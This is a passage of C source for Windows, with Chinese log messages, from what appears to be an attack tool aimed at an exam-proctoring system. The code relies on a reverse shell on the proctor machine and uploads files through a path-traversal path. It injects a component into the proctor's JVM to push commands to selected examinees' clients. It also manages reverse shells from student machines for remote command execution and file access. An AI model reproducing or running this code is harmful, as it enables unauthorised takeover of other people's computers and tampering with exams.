             code, type, s->room[0] ? s->room : "1", s->mac);
    st = http_upload("../../../../Tools/Kernel/push3012.ini",
                     (unsigned char *)ini, (DWORD)strlen(ini));
    if (st != 200) return 0;
    snprintf(cmd, sizeof(cmd),
             "if exist push3012.bat (call push3012.bat) else "
             "if exist ..\\Tools\\Kernel\\push3012.bat (call ..\\Tools\\Kernel\\push3012.bat) else "
             "(call Tools\\Kernel\\push3012.bat) & echo __END__");
    return sh_exec(cmd, out, 30000);
}

static int push_log_ok(const char *out) {
    return out && strstr(out, "[+] handlerSingleton") && strstr(out, "-> true");
}

static DWORD WINAPI push_cmd_thread(LPVOID param) {
    PUSHCMD *pc = (PUSHCMD *)param;
    STUDENT s;
    char m[360];
    char *out = NULL;
    int ok = 0;

    if (!pc) return 1;
    if (pc->idx < 0 || pc->idx >= g_stuN) {
        stu_log("[!] 请先在名单里选择一个考生");
        free(pc);
        return 1;
    }
    s = g_stu[pc->idx];
    if (!s.mac[0]) {
        stu_log("[!] 该考生没有 ecpKey（名单可能过期，请刷新）");
        free(pc);
        return 1;
    }
    if (g_shell == INVALID_SOCKET) {
        stu_log("[!] 单考生控制需要先建立监考端反弹 shell（注入组件靠它执行）");
        free(pc);
        return 1;
    }

    snprintf(m, sizeof(m), "[*] 向 %s（座位 %s / %s）下发：%s",
             s.name, s.seat, s.mac, pc->label);
    stu_log(m);

    EnterCriticalSection(&g_pushLock);
    upload_push_pkg();
    if (!run_push_once(&s, pc->code, "agent", &out) || !push_log_ok(out)) {
        free(out);
        out = NULL;
        run_push_once(&s, pc->code, "client", &out);
    }
    if (push_log_ok(out)) ok = 1;
    LeaveCriticalSection(&g_pushLock);

    if (ok) {
        snprintf(m, sizeof(m), "[+] 已下发：%s -> %s", pc->label, s.name);
        stu_log(m);
    } else {
        stu_log("[!] 下发失败，注入器日志：");
        if (out) dump_out_lines(out);
        else stu_log("（没有拿到日志：检查监考端是否为 32 位 JVM、注入是否被安全软件拦截）");
    }
    free(out);
    free(pc);
    return 0;
}

void push_client_async(int idx, int code, const char *label) {
    PUSHCMD *pc;
    if (g_shell == INVALID_SOCKET) {
        stu_log("[!] 单考生控制需要先建立监考端反弹 shell");
        return;
    }
    pc = (PUSHCMD *)calloc(1, sizeof(*pc));
    if (!pc) return;
    pc->idx = idx;
    pc->code = code;
    snprintf(pc->label, sizeof(pc->label), "%s", label ? label : "命令");
    CreateThread(NULL, 0, push_cmd_thread, pc, 0, NULL);
}


DWORD WINAPI student_recv(LPVOID unused) {
    char buf[1024];
    int n;
    SOCKET s = g_student;
    (void)unused;
    if (s == INVALID_SOCKET) return 0;
    for (;;) {
        n = recv(s, buf, sizeof(buf), 0);
        if (n == SOCKET_ERROR) {
            if (WSAGetLastError() == WSAETIMEDOUT) continue;
            break;
        }
        if (n <= 0) break;
        {
            int captured = 0;
            EnterCriticalSection(&g_stuCapLock);
            if (g_stuCapOn) {
                size_t need = g_stuCapLen + (size_t)n + 1;
                if (need > g_stuCapCap) {
                    size_t nc = g_stuCapCap ? g_stuCapCap * 2 : 65536;
                    while (nc < need) nc *= 2;
                    if (nc > (size_t)16 * 1024 * 1024) nc = 16 * 1024 * 1024;
                    g_stuCap = realloc(g_stuCap, nc);
                    g_stuCapCap = nc;
                }
                if (g_stuCapLen + (size_t)n < g_stuCapCap) {
                    memcpy(g_stuCap + g_stuCapLen, buf, n);
                    g_stuCapLen += n;
                    g_stuCap[g_stuCapLen] = 0;
                }
                captured = 1;
            }
            LeaveCriticalSection(&g_stuCapLock);
            if (!captured) {
                char *out = malloc(n + 1);
                if (!out) continue;
                memcpy(out, buf, n);
                out[n] = 0;
                PostMessageA(g_main, WM_STUDENTOUT, 0, (LPARAM)out);
            }
        }
    }
    /* 只由仍持有该 socket 的线程收尾，避免切换考生时误关新连接 */
    if (g_student == s) {
        g_student = INVALID_SOCKET;
        closesocket(s);
        stu_log("[!] 考生 shell 已断开");
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
    }
    return 0;
}
void student_send_cmd(const char *cmd) {
    char buf[4096];
    if (g_student == INVALID_SOCKET) return;
    snprintf(buf, sizeof(buf), "%s\r\n", cmd);
    send(g_student, buf, (int)strlen(buf), 0);
}

/* 取消正在等待的考生回连 / 关闭当前考生 shell。返回列表、重复下发前都调用，
 * 否则旧监听还占着端口，新的一次 bind 会失败。 */
void stu_cancel(void) {
    SOCKET srv, st;
    InterlockedIncrement(&g_stuGen);
    EnterCriticalSection(&g_stuLock);
    srv = g_stuSrv;
    g_stuSrv = INVALID_SOCKET;
    st = g_student;
    g_student = INVALID_SOCKET;
    LeaveCriticalSection(&g_stuLock);
    if (srv != INVALID_SOCKET) closesocket(srv);
    if (st != INVALID_SOCKET) closesocket(st);
}

static int stu_cap_wait(const char *pat, DWORD ms) {
    DWORD w = 0;
    int ok = 0;
    while (w < ms) {
        Sleep(50);
        w += 50;
        EnterCriticalSection(&g_stuCapLock);
        ok = g_stuCap && strstr(g_stuCap, pat);
        LeaveCriticalSection(&g_stuCapLock);
        if (ok) break;
    }
    return ok;
}

/* 在考生 shell 上执行一条命令并抓取输出（文件管理用）。 */
int stu_exec(const char *cmd, char **out, DWORD timeoutMs) {
    int seen = 0;
    char *copy = NULL, line[4200];
    if (!g_stuInited) stu_init();
    EnterCriticalSection(&g_stuIo);
    if (g_student == INVALID_SOCKET) {
        LeaveCriticalSection(&g_stuIo);
        return 0;
    }
    EnterCriticalSection(&g_stuCapLock);
    g_stuCapLen = 0;
    g_stuCapOn = 1;
    if (g_stuCap) g_stuCap[0] = 0;
    LeaveCriticalSection(&g_stuCapLock);

    student_send_cmd("echo __SYNC__");
    stu_cap_wait("__SYNC__", 3000);

    EnterCriticalSection(&g_stuCapLock);
    g_stuCapLen = 0;
    if (g_stuCap) g_stuCap[0] = 0;
    LeaveCriticalSection(&g_stuCapLock);

    snprintf(line, sizeof(line), "%s & echo __END__", cmd);
    student_send_cmd(line);
    seen = stu_cap_wait("__END__", timeoutMs);

    EnterCriticalSection(&g_stuCapLock);
    g_stuCapOn = 0;
    if (g_stuCap && g_stuCapLen) {
        copy = malloc(g_stuCapLen + 1);
        if (copy) {
            memcpy(copy, g_stuCap, g_stuCapLen);
            copy[g_stuCapLen] = 0;
        }
    }
    LeaveCriticalSection(&g_stuCapLock);
    if (out) *out = copy;
    else free(copy);
    LeaveCriticalSection(&g_stuIo);
    return seen;
}
